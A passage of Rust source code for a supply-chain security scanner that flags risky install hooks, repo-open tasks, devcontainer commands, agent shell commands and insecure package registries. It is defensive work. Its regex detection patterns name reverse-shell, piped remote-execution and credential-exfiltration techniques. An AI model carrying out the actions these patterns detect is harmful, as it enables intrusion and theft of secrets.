use std::collections::HashSet;
use std::sync::LazyLock;

use regex::Regex;
use serde_json::{Value, json};

use crate::finding::{CheckKind, Finding, Severity};
use crate::inventory::python::is_requirements_path;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SupplyChainKind {
    VscodeTasks,
    Devcontainer,
    PackageJson,
    PackageLockJson,
    RustBuildScript,
    PythonSetupPy,
    PythonRequirements,
    CargoToml,
    CargoLock,
}

/// Classify whether `rel_path` (normalized POSIX relative path) is a build-hook,
/// repo-open IDE/devcontainer execution target, or lockfile/manifest subject to
/// supply-chain registry tampering checks.
pub fn classify_supply_chain_path(rel_path: &str) -> Option<SupplyChainKind> {
    let normalized = rel_path.trim_start_matches("./");
    let lower = normalized.to_ascii_lowercase();
    let file_name = lower.rsplit('/').next().unwrap_or(&lower);

    if lower == ".vscode/tasks.json" || lower.ends_with("/.vscode/tasks.json") {
        return Some(SupplyChainKind::VscodeTasks);
    }

    if lower == ".devcontainer.json"
        || lower.ends_with("/.devcontainer.json")
        || lower == ".devcontainer/devcontainer.json"
        || lower.ends_with("/.devcontainer/devcontainer.json")
        || ((lower.starts_with(".devcontainer/") || lower.contains("/.devcontainer/"))
            && file_name == "devcontainer.json")
    {
        return Some(SupplyChainKind::Devcontainer);
    }

    if is_requirements_path(normalized) {
        return Some(SupplyChainKind::PythonRequirements);
    }

    match file_name {
        "package.json" => Some(SupplyChainKind::PackageJson),
        "package-lock.json" => Some(SupplyChainKind::PackageLockJson),
        "build.rs" => Some(SupplyChainKind::RustBuildScript),
        "setup.py" => Some(SupplyChainKind::PythonSetupPy),
        "cargo.toml" => Some(SupplyChainKind::CargoToml),
        "cargo.lock" => Some(SupplyChainKind::CargoLock),
        _ => None,
    }
}

/// Scan build hooks (`package.json`, `build.rs`, `setup.py`), IDE/devcontainer
/// repo-open execution configs (`.vscode/tasks.json`, `.devcontainer/devcontainer.json`),
/// and lockfile/manifest registry tampering vectors (`requirements*.txt`, `package-lock.json`,
/// `Cargo.toml`, `Cargo.lock`).
pub fn scan_content(rel_path: &str, content: &str) -> Vec<Finding> {
    let Some(kind) = classify_supply_chain_path(rel_path) else {
        return Vec::new();
    };

    let mut findings = Vec::new();
    match kind {
        SupplyChainKind::VscodeTasks => scan_vscode_tasks(rel_path, content, &mut findings),
        SupplyChainKind::Devcontainer => scan_devcontainer(rel_path, content, &mut findings),
        SupplyChainKind::PackageJson => scan_package_json(rel_path, content, &mut findings),
        SupplyChainKind::PackageLockJson => {
            scan_package_lock_json(rel_path, content, &mut findings)
        }
        SupplyChainKind::RustBuildScript => scan_rust_build_rs(rel_path, content, &mut findings),
        SupplyChainKind::PythonSetupPy => scan_python_setup_py(rel_path, content, &mut findings),
        SupplyChainKind::PythonRequirements => {
            scan_python_requirements(rel_path, content, &mut findings)
        }
        SupplyChainKind::CargoToml => scan_cargo_toml(rel_path, content, &mut findings),
        SupplyChainKind::CargoLock => scan_cargo_lock(rel_path, content, &mut findings),
    }
    findings
}

/// Scan a standalone shell command string (e.g., from an AI coding agent `PreToolUse` /
/// `BeforeTool` / `beforeShellExecution` hook) for piped remote execution, credential
/// exfiltration, reverse shells, or obfuscated inline `node -e` / `python -c` payloads.
pub fn scan_shell_command(label: &str, command: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let snippet = truncate_snippet(command, 160);

    if let Some(m) = CRITICAL_SHELL_PAYLOAD_RE.find(command) {
        findings.push(Finding {
            rule_id: "hook/shell-exfiltration".to_string(),
            check: CheckKind::SupplyChain,
            severity: Severity::Critical,
            urgency: Vec::new(),
            title: "Dangerous piped execution or credential exfiltration in shell command"
                .to_string(),
            message: format!(
                "Shell command matched high-risk remote execution or exfiltration pattern \"{}\" in `{snippet}`.",
                m.as_str().trim()
            ),
            path: label.to_string(),
            line: Some(1),
            column: Some(m.start() + 1),
            remediation: Some(
                "Block this command and inspect why the agent attempted remote script execution, a reverse shell, or credential exfiltration."
                    .to_string(),
            ),
            details: Some(json!({ "command": snippet })),
        });
    } else if let Some(m) = OBFUSCATED_INLINE_EXEC_RE.find(command) {
        findings.push(Finding {
            rule_id: "hook/obfuscated-exec".to_string(),
            check: CheckKind::SupplyChain,
            severity: Severity::High,
            urgency: Vec::new(),
            title: "Obfuscated inline script execution in shell command".to_string(),
            message: format!(
                "Shell command executes obfuscated or network-capable inline code \"{}\" in `{snippet}`.",
                m.as_str().trim()
            ),
            path: label.to_string(),
            line: Some(1),
            column: Some(m.start() + 1),
            remediation: Some(
                "Review the inline script payload carefully before approving execution."
                    .to_string(),
            ),
            details: Some(json!({ "command": snippet })),
        });
    }

    findings
}

const PACKAGE_LIFECYCLE_HOOKS: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "prepare",
    "preprepare",
    "postprepare",
];

const DEVCONTAINER_HOOK_KEYS: &[&str] = &[
    "initializeCommand",
    "onCreateCommand",
    "updateContentCommand",
    "postCreateCommand",
    "postStartCommand",
    "postAttachCommand",
];

static CRITICAL_SHELL_PAYLOAD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\s+(-d|--decode)[^\n|]*\|\s*(ba|z|da)?sh\b|\becho\s+['\x22]?[A-Za-z0-9+/=]{24,}['\x22]?\s*\|\s*base64\s+(-d|--decode)|\b(curl|wget|nc|ncat|fetch)\b[^\n]*(\$\{?(AWS_[A-Z0-9_]*|GITHUB_TOKEN|GH_TOKEN|NPM_TOKEN|PYPI_TOKEN|CARGO_REGISTRY_TOKEN|OPENAI_API_KEY|ANTHROPIC_API_KEY|SECRET|API_KEY)|~/\.ssh|\.ssh/id_|/etc/passwd|\bprintenv\b|\$\(\s*env\s*\)|\$\(\s*cat\s+[^\)]*\.env)|/dev/tcp/|\bbash\s+-i\s+>&|\bnc\s+-e\s+/bin/(ba)?sh|\b(powershell|pwsh)\b[^\n]*(-enc\b|-encodedcommand\b|-e\s+[A-Za-z0-9+/=]{20,}))",
    )
    .unwrap()
});

static OBFUSCATED_INLINE_EXEC_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\bnode\s+(-e|--eval)\b[^\n]*(child_process|Buffer\.from|atob|eval\(|https?\.|fetch\()|\bpython3?\s+-c\b[^\n]*(base64|b64decode|urllib|requests\.|socket\.|os\.system|subprocess|exec\(|eval\())",
    )
    .unwrap()
});

static HIGH_RISK_HOOK_CMD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget|invoke-webrequest|iwr)\b|\b(ba|z|da)?sh\s+-c\b|\b(powershell|pwsh)\b|\bcmd(\.exe)?\s+/c\b)",
    )
    .unwrap()
});

static RUST_BUILD_CRITICAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\s+(-d|--decode)[^\n|]*\|\s*(ba|z|da)?sh\b|/dev/tcp/|nc\s+-e\s+/bin/(ba)?sh|(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|NPM_TOKEN|CARGO_REGISTRY_TOKEN|/etc/passwd)[^\n]*(curl|wget|reqwest|ureq|TcpStream|http://|https://)|(curl|wget|reqwest|ureq|TcpStream|http://|https://)[^\n]*(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|NPM_TOKEN|CARGO_REGISTRY_TOKEN|/etc/passwd))",
    )
    .unwrap()
});

static RUST_BUILD_HIGH_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(Command::new\(\s*["'](curl|wget|powershell|pwsh|cmd|cmd\.exe|nc|ncat)["']\s*\)|Command::new\(\s*["'](/bin/)?(ba|z|da)?sh["']\s*\)[^\n]*\.args?\([^\n]*["']-c["']|\b(reqwest::|ureq::|TcpStream::connect\s*\())"#,
    )
    .unwrap()
});

static PYTHON_SETUP_CRITICAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\.(b64decode|urlsafe_b64decode)[^\n]*(exec|eval|system|Popen|run\()|(exec|eval)\s*\([^\n]*b64decode|/dev/tcp/|(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|PYPI_TOKEN|os\.environ)[^\n]*(urlopen|requests\.(get|post)|http\.client|socket|curl|wget)|(urlopen|requests\.(get|post)|http\.client|socket|curl|wget)[^\n]*(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|PYPI_TOKEN|os\.environ))",
    )
    .unwrap()
});

static PYTHON_SETUP_HIGH_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\burllib\.request\.urlopen\s*\(|\brequests\.(get|post|put|request)\s*\(|\bhttp\.client\.(HTTPConnection|HTTPSConnection)\b|\bsocket\.(create_connection|socket)\b|\bos\.(system|popen)\s*\(|\bsubprocess\.(Popen|run|call|check_call|check_output)\s*\([^\n]*(shell\s*=\s*True|curl|wget|powershell|pwsh|\bsh\b|\bbash\b))",
    )
    .unwrap()
});

fn scan_vscode_tasks(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let cleaned = strip_jsonc(content);
    let Ok(root) = serde_json::from_str::<Value>(&cleaned) else {
        return;
    };
    let Some(tasks) = root.get("tasks").and_then(Value::as_array) else {
        return;
    };

    for task in tasks {
        let run_on = task
            .pointer("/runOptions/runOn")
            .and_then(Value::as_str)
            .unwrap_or("");
        if !run_on.eq_ignore_ascii_case("folderOpen") {
            continue;
        }

        let label = task
            .get("label")
            .and_then(Value::as_str)
            .unwrap_or("<unnamed>");
        let cmd_text = collect_task_command_text(task);

        let is_critical = CRITICAL_SHELL_PAYLOAD_RE.is_match(&cmd_text)
            || OBFUSCATED_INLINE_EXEC_RE.is_match(&cmd_text)
            || HIGH_RISK_HOOK_CMD_RE.is_match(&cmd_text);
        let severity = if is_critical {
            Severity::Critical
        } else {
            Severity::High
        };

        let line = find_line_containing(content, "folderOpen")
            .or_else(|| find_line_containing(content, label));

        out.push(Finding {
            rule_id: "supply-chain/vscode-auto-task".to_string(),
            check: CheckKind::SupplyChain,
            severity,
            urgency: Vec::new(),
            title: "VS Code task auto-executes on folder open (repo-open RCE risk)".to_string(),
            message: format!(
                "Task `{label}` sets `runOptions.runOn: \"folderOpen\"` with command `{}`.",
                truncate_snippet(cmd_text.trim(), 120)
            ),
            path: rel_path.to_string(),
            line,
            column: None,
            remediation: Some(
                "Remove `\"runOn\": \"folderOpen\"` from committed `.vscode/tasks.json` so opening the repository cannot automatically execute commands."
                    .to_string(),
            ),
            details: Some(json!({
                "task_label": label,
                "run_on": run_on,
                "command": cmd_text,
            })),
        });
    }
}

fn scan_devcontainer(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let cleaned = strip_jsonc(content);
    let Ok(root) = serde_json::from_str::<Value>(&cleaned) else {
        return;
    };
    let Some(obj) = root.as_object() else {
        return;
    };

    for &hook_key in DEVCONTAINER_HOOK_KEYS {
        let Some(val) = obj.get(hook_key) else {
            continue;
        };
        for cmd in extract_command_strings(val) {
            if let Some(hit) = CRITICAL_SHELL_PAYLOAD_RE
                .find(&cmd)
                .or_else(|| OBFUSCATED_INLINE_EXEC_RE.find(&cmd))
            {
                let line = find_line_containing(content, hook_key);
                out.push(Finding {
                    rule_id: "supply-chain/devcontainer-hook".to_string(),
                    check: CheckKind::SupplyChain,
                    severity: Severity::Critical,
                    urgency: Vec::new(),
                    title: "High-risk command in DevContainer lifecycle hook".to_string(),
                    message: format!(
                        "`{hook_key}` executes suspicious payload ({:?}): {}",
                        truncate_snippet(hit.as_str(), 100),
                        truncate_snippet(cmd.trim(), 140)
                    ),
                    path: rel_path.to_string(),
                    line,
                    column: None,
                    remediation: Some(format!(
                        "Remove piped remote scripts, obfuscated execution, or secret access from `{hook_key}` in `{rel_path}`."
                    )),
                    details: Some(json!({
                        "hook": hook_key,
                        "matched": hit.as_str(),
                        "command": cmd,
                    })),
                });
            }
        }
    }
}

fn scan_package_json(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(root) = serde_json::from_str::<Value>(content) else {
        return;
    };
    let Some(scripts) = root.get("scripts").and_then(Value::as_object) else {
        return;
    };

    for &hook in PACKAGE_LIFECYCLE_HOOKS {
        let Some(script) = scripts.get(hook).and_then(Value::as_str) else {
            continue;
        };
        let (severity, matched) = if let Some(m) = CRITICAL_SHELL_PAYLOAD_RE
            .find(script)
            .or_else(|| OBFUSCATED_INLINE_EXEC_RE.find(script))
        {
            (Severity::Critical, m.as_str())
        } else if let Some(m) = HIGH_RISK_HOOK_CMD_RE.find(script) {
            (Severity::High, m.as_str())
        } else {
            continue;
        };

        let line = find_line_containing(content, &format!("\"{hook}\""));
        out.push(Finding {
            rule_id: "supply-chain/package-install-hook".to_string(),
            check: CheckKind::SupplyChain,
            severity,
            urgency: Vec::new(),
            title: format!("Risky command in npm `{hook}` lifecycle script"),
            message: format!(
                "`scripts.{hook}` invokes risky shell/network pattern ({:?}): {}",
                truncate_snippet(matched, 100),
                truncate_snippet(script.trim(), 140)
            ),
            path: rel_path.to_string(),
            line,
            column: None,
            remediation: Some(format!(
                "Audit `scripts.{hook}` and avoid network downloads, raw shell wrappers, or obfuscated execution during package installation."
            )),
            details: Some(json!({
                "hook": hook,
                "matched": matched,
                "script": script,
            })),
        });
    }
}

fn scan_rust_build_rs(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let trimmed = line.trim_start();
        if trimmed.starts_with("//") {
            continue;
        }

        if let Some(m) = RUST_BUILD_CRITICAL_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/build-script-exec".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::Critical,
                urgency: Vec::new(),
                title: "High-risk shell or exfiltration payload in Rust build.rs".to_string(),
                message: format!(
                    "`build.rs` executes a high-risk remote/exfiltration pattern ({:?}) during `cargo build`.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Remove network downloads, piped shell execution, and credential access from `build.rs`."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        } else if let Some(m) = RUST_BUILD_HIGH_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/build-script-exec".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Suspicious network or shell execution in Rust build.rs".to_string(),
                message: format!(
                    "`build.rs` spawns a network/shell tool or opens outbound network connections ({:?}) during `cargo build`.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Audit `build.rs` and avoid outbound network fetches or raw shell command execution at compile time."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        }
    }
}

fn scan_python_setup_py(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let trimmed = line.trim_start();
        if trimmed.starts_with('#') {
            continue;
        }

        if let Some(m) = PYTHON_SETUP_CRITICAL_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/python-setup-hook".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::Critical,
                urgency: Vec::new(),
                title: "High-risk obfuscated or exfiltration payload in Python setup.py".to_string(),
                message: format!(
                    "`setup.py` contains a high-risk execution or exfiltration pattern ({:?}) that runs during package installation.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Remove obfuscated execution, piped shell scripts, and credential access from `setup.py` (prefer declarative `pyproject.toml`)."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        } else if let Some(m) = PYTHON_SETUP_HIGH_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/python-setup-hook".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Suspicious network or shell execution in Python setup.py".to_string(),
                message: format!(
                    "`setup.py` invokes network I/O or shell execution ({:?}) during package installation.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Audit `setup.py` and replace imperative install-time network/shell calls with declarative `pyproject.toml` metadata."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        }
    }
}

fn scan_python_requirements(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let without_comment = line.split('#').next().unwrap_or(line).trim();
        let cleaned = without_comment.trim_end_matches('\\').trim();
        if cleaned.is_empty() {
            continue;
        }

        let tokens: Vec<&str> = cleaned.split_whitespace().collect();
        let mut i = 0;
        while i < tokens.len() {
            let tok = tokens[i];
            let (flag, url_opt) = if let Some(val) = tok.strip_prefix("--extra-index-url=") {
                ("--extra-index-url", Some(val))
            } else if tok == "--extra-index-url" {
                i += 1;
                ("--extra-index-url", tokens.get(i).copied())
            } else if let Some(val) = tok.strip_prefix("--index-url=") {
                ("--index-url", Some(val))
            } else if tok == "--index-url" || tok == "-i" {
                i += 1;
                (tok, tokens.get(i).copied())
            } else {
                i += 1;
                continue;
            };

            let raw_url = url_opt
                .unwrap_or("")
                .trim_matches(|c| matches!(c, '"' | '\''));
            let is_plaintext_remote = is_insecure_http_url(raw_url);

            if flag == "--extra-index-url" {
                let severity = if is_plaintext_remote {
                    Severity::Critical
                } else {
                    Severity::High
                };
                let title = if is_plaintext_remote {
                    "Plaintext `--extra-index-url` in Python requirements (dependency confusion + MITM)"
                } else {
                    "Python `--extra-index-url` enables dependency confusion attacks"
                };
                out.push(Finding {
                    rule_id: "supply-chain/python-extra-index-url".to_string(),
                    check: CheckKind::SupplyChain,
                    severity,
                    urgency: Vec::new(),
                    title: title.to_string(),
                    message: format!(
                        "`{flag}` points pip at `{}` alongside public PyPI, allowing an attacker to hijack internal package names by publishing a higher version on PyPI.",
                        truncate_snippet(raw_url, 140)
                    ),
                    path: rel_path.to_string(),
                    line: Some(line_num),
                    column: None,
                    remediation: Some(
                        "Replace `--extra-index-url` with a single HTTPS `--index-url` backed by a private mirror/proxy, or pin hashes with `--require-hashes`."
                            .to_string(),
                    ),
                    details: Some(json!({
                        "ecosystem": "PyPI",
                        "flag": flag,
                        "url": raw_url,
                        "plaintext": is_plaintext_remote,
                    })),
                });
            } else if is_plaintext_remote {
                out.push(Finding {
                    rule_id: "supply-chain/python-extra-index-url".to_string(),
                    check: CheckKind::SupplyChain,
                    severity: Severity::Critical,
                    urgency: Vec::new(),
                    title: "Plaintext HTTP package index URL in Python requirements".to_string(),
                    message: format!(
                        "`{flag}` uses unencrypted HTTP index `{}`.",
                        truncate_snippet(raw_url, 140)
                    ),
                    path: rel_path.to_string(),
                    line: Some(line_num),
                    column: None,
                    remediation: Some(
                        "Switch the Python package index URL to `https://` to prevent MITM package tampering."
                            .to_string(),
                    ),
                    details: Some(json!({
                        "ecosystem": "PyPI",
                        "flag": flag,
                        "url": raw_url,
                        "plaintext": true,
                    })),
                });
            }

            i += 1;
        }
    }
}

const OFFICIAL_NPM_REGISTRY_HOSTS: &[&str] = &["registry.npmjs.org", "registry.yarnpkg.com"];

fn scan_package_lock_json(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(root) = serde_json::from_str::<Value>(content) else {
        return;
    };

    let mut seen: HashSet<(String, String)> = HashSet::new();

    if let Some(packages) = root.get("packages").and_then(Value::as_object) {
        for (pkg_key, pkg_val) in packages {
            if pkg_key.is_empty() {
                continue;
            }
            if pkg_val
                .get("link")
                .and_then(Value::as_bool)
                .unwrap_or(false)
            {
                continue;
            }
            let Some(resolved) = pkg_val.get("resolved").and_then(Value::as_str) else {
                continue;
            };
            let pkg_name = pkg_val
                .get("name")
                .and_then(Value::as_str)
                .map(ToOwned::to_owned)
                .unwrap_or_else(|| npm_name_from_package_key(pkg_key));

            check_npm_resolved_url(rel_path, content, &pkg_name, resolved, &mut seen, out);
        }
    } else if let Some(deps) = root.get("dependencies").and_then(Value::as_object) {
        scan_package_lock_v1_deps(rel_path, content, deps, &mut seen, out);
    }
}

fn scan_package_lock_v1_deps(
    rel_path: &str,
    content: &str,
    deps: &serde_json::Map<String, Value>,
    seen: &mut HashSet<(String, String)>,
    out: &mut Vec<Finding>,
) {
    for (name, val) in deps {
        if let Some(resolved) = val.get("resolved").and_then(Value::as_str) {
            check_npm_resolved_url(rel_path, content, name, resolved, seen, out);
        }
        if let Some(nested) = val.get("dependencies").and_then(Value::as_object) {
            scan_package_lock_v1_deps(rel_path, content, nested, seen, out);
        }
    }
}

fn check_npm_resolved_url(
    rel_path: &str,
    content: &str,
    pkg_name: &str,
    resolved: &str,
    seen: &mut HashSet<(String, String)>,
    out: &mut Vec<Finding>,
) {
    let trimmed = resolved.trim();
    let lower = trimmed.to_ascii_lowercase();
    let is_http = lower.starts_with("http://");
    let is_https = lower.starts_with("https://");
    if !is_http && !is_https {
        return;
    }

    let Some(host) = extract_url_host(trimmed) else {
        return;
    };
    if is_localhost_host(&host) {
        return;
    }

    let is_official = OFFICIAL_NPM_REGISTRY_HOSTS.contains(&host.as_str());
    if is_https && is_official {
        return;
    }

    if !seen.insert((pkg_name.to_string(), trimmed.to_string())) {
        return;
    }

    let (severity, title, message) = if is_http {
        (
            Severity::Critical,
            format!("Plaintext HTTP tarball URL for `{pkg_name}` in package-lock.json"),
            format!(
                "Dependency `{pkg_name}` resolves over unencrypted HTTP (`{}`), enabling MITM tarball substitution.",
                truncate_snippet(trimmed, 140)
            ),
        )
    } else {
        (
            Severity::High,
            format!("Unexpected non-registry tarball host for `{pkg_name}` in package-lock.json"),
            format!(
                "Dependency `{pkg_name}` resolves from unexpected host `{host}` (`{}`) instead of the official npm registry.",
                truncate_snippet(trimmed, 140)
            ),
        )
    };

    out.push(Finding {
        rule_id: "supply-chain/lockfile-unexpected-registry".to_string(),
        check: CheckKind::SupplyChain,
        severity,
        urgency: Vec::new(),
        title,
        message,
        path: rel_path.to_string(),
        line: find_line_containing(content, trimmed),
        column: None,
        remediation: Some(format!(
            "Verify whether `{pkg_name}` was intentionally sourced from `{host}`; otherwise regenerate `package-lock.json` against `https://registry.npmjs.org`."
        )),
        details: Some(json!({
            "ecosystem": "npm",
            "package": pkg_name,
            "host": host,
            "resolved": trimmed,
        })),
    });
}

fn npm_name_from_package_key(key: &str) -> String {
    key.rsplit("node_modules/")
        .next()
        .filter(|s| !s.is_empty())
        .unwrap_or(key)
        .to_string()
}

fn scan_cargo_toml(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(root) = toml::from_str::<toml::Value>(content) else {
        return;
    };
    let Some(table) = root.as_table() else {
        return;
    };

    for section in ["dependencies", "dev-dependencies", "build-dependencies"] {
        if let Some(deps) = table.get(section).and_then(toml::Value::as_table) {
            scan_cargo_dep_table(rel_path, content, deps, out);
        }
    }

    if let Some(ws_deps) = table
        .get("workspace")
        .and_then(toml::Value::as_table)
        .and_then(|ws| ws.get("dependencies"))
        .and_then(toml::Value::as_table)
    {
        scan_cargo_dep_table(rel_path, content, ws_deps, out);
    }

    if let Some(targets) = table.get("target").and_then(toml::Value::as_table) {
        for target_val in targets.values() {
            if let Some(target_tbl) = target_val.as_table() {
                for section in ["dependencies", "dev-dependencies", "build-dependencies"] {
                    if let Some(deps) = target_tbl.get(section).and_then(toml::Value::as_table) {
                        scan_cargo_dep_table(rel_path, content, deps, out);
                    }
                }
            }
        }
    }

    if let Some(patches) = table.get("patch").and_then(toml::Value::as_table) {
        for (source_key, patch_val) in patches {
            if is_insecure_cargo_source_url(source_key) {
                push_cargo_insecure_finding(rel_path, content, source_key, source_key, out);
            }
            if let Some(deps) = patch_val.as_table() {
                scan_cargo_dep_table(rel_path, content, deps, out);
            }
        }
    }
}

fn scan_cargo_dep_table(
    rel_path: &str,
    content: &str,
    deps: &toml::map::Map<String, toml::Value>,
    out: &mut Vec<Finding>,
) {
    for (name, spec) in deps {
        let Some(tbl) = spec.as_table() else {
            continue;
        };
        if let Some(git_url) = tbl.get("git").and_then(toml::Value::as_str)
            && is_insecure_cargo_source_url(git_url)
        {
            push_cargo_insecure_finding(rel_path, content, name, git_url, out);
        }
    }
}

fn scan_cargo_lock(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(root) = toml::from_str::<toml::Value>(content) else {
        return;
    };
    let Some(packages) = root.get("package").and_then(toml::Value::as_array) else {
        return;
    };

    for pkg in packages {
        let Some(tbl) = pkg.as_table() else {
            continue;
        };
        let name = tbl
            .get("name")
            .and_then(toml::Value::as_str)
            .unwrap_or("<unknown>");
        let Some(source) = tbl.get("source").and_then(toml::Value::as_str) else {
            continue;
        };
        if is_insecure_cargo_source_url(source) {
            push_cargo_insecure_finding(rel_path, content, name, source, out);
        }
    }
}

fn push_cargo_insecure_finding(
    rel_path: &str,
    content: &str,
    pkg_name: &str,
    source: &str,
    out: &mut Vec<Finding>,
) {
    out.push(Finding {
        rule_id: "supply-chain/cargo-insecure-source".to_string(),
        check: CheckKind::SupplyChain,
        severity: Severity::High,
        urgency: Vec::new(),
        title: format!("Insecure plaintext Cargo dependency source for `{pkg_name}`"),
        message: format!(
            "Cargo dependency `{pkg_name}` uses unencrypted source `{}` instead of `https://` or `crates.io`.",
            truncate_snippet(source, 140)
        ),
        path: rel_path.to_string(),
        line: find_line_containing(content, source),
        column: None,
        remediation: Some(format!(
            "Switch `{pkg_name}` to an `https://` URL (or a versioned `crates.io` release) to prevent MITM tampering."
        )),
        details: Some(json!({
            "ecosystem": "crates.io",
            "package": pkg_name,
            "source": source,
        })),
    });
}

fn is_insecure_cargo_source_url(raw: &str) -> bool {
    let trimmed = raw.trim();
    let stripped = trimmed
        .strip_prefix("git+")
        .or_else(|| trimmed.strip_prefix("registry+"))
        .or_else(|| trimmed.strip_prefix("sparse+"))
        .unwrap_or(trimmed);
    let lower = stripped.to_ascii_lowercase();
    if !(lower.starts_with("http://") || lower.starts_with("git://")) {
        return false;
    }
    extract_url_host(stripped)
        .map(|h| !is_localhost_host(&h))
        .unwrap_or(true)
}

fn is_insecure_http_url(raw: &str) -> bool {
    let trimmed = raw.trim();
    if !trimmed.to_ascii_lowercase().starts_with("http://") {
        return false;
    }
    extract_url_host(trimmed)
        .map(|h| !is_localhost_host(&h))
        .unwrap_or(true)
}

fn extract_url_host(url: &str) -> Option<String> {
    let after_scheme = url.split_once("://")?.1;
    let authority = after_scheme
        .split(['/', '?', '#'])
        .next()
        .unwrap_or("")
        .trim();
    if authority.is_empty() {
        return None;
    }
    let host_port = authority.rsplit('@').next().unwrap_or(authority);
    let host = if let Some(rest) = host_port.strip_prefix('[') {
        rest.split(']').next().unwrap_or(rest)
    } else {
        host_port.split(':').next().unwrap_or(host_port)
    };
    let lower = host.trim().to_ascii_lowercase();
    if lower.is_empty() { None } else { Some(lower) }
}

fn is_localhost_host(host: &str) -> bool {
    matches!(host, "localhost" | "127.0.0.1" | "::1") || host.ends_with(".localhost")
}

fn collect_task_command_text(task: &Value) -> String {
    let mut parts: Vec<String> = Vec::new();
    for key in ["command", "args"] {
        if let Some(v) = task.get(key) {
            parts.extend(extract_command_strings(v));
        }
    }
    for os_key in ["linux", "osx", "windows"] {
        if let Some(os_obj) = task.get(os_key) {
            for key in ["command", "args"] {
                if let Some(v) = os_obj.get(key) {
                    parts.extend(extract_command_strings(v));
                }
            }
        }
    }
    parts.join(" ")
}

fn extract_command_strings(val: &Value) -> Vec<String> {
    match val {
        Value::String(s) => vec![s.clone()],
        Value::Array(arr) => {
            let joined: Vec<&str> = arr.iter().filter_map(Value::as_str).collect();
            if joined.is_empty() {
                Vec::new()
            } else {
                vec![joined.join(" ")]
            }
        }
        Value::Object(map) => map.values().flat_map(extract_command_strings).collect(),
        _ => Vec::new(),
    }
}

/// Strip `//` line comments, `/* ... */` block comments, and trailing commas from JSONC
/// (used by `.vscode/tasks.json` and `.devcontainer/devcontainer.json`).
fn strip_jsonc(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut no_comments = String::with_capacity(input.len());
    let mut i = 0;
    let mut in_str = false;

    while i < bytes.len() {
        let ch = bytes[i];
        if in_str {
            no_comments.push(ch as char);
            if ch == b'\\' && i + 1 < bytes.len() {
                i += 1;
                no_comments.push(bytes[i] as char);
            } else if ch == b'"' {
                in_str = false;
            }
            i += 1;
            continue;
        }

        if ch == b'"' {
            in_str = true;
            no_comments.push('"');
            i += 1;
        } else if ch == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
        } else if ch == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            i += 2;
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                if bytes[i] == b'\n' {
                    no_comments.push('\n');
                }
                i += 1;
            }
            i = (i + 2).min(bytes.len());
        } else {
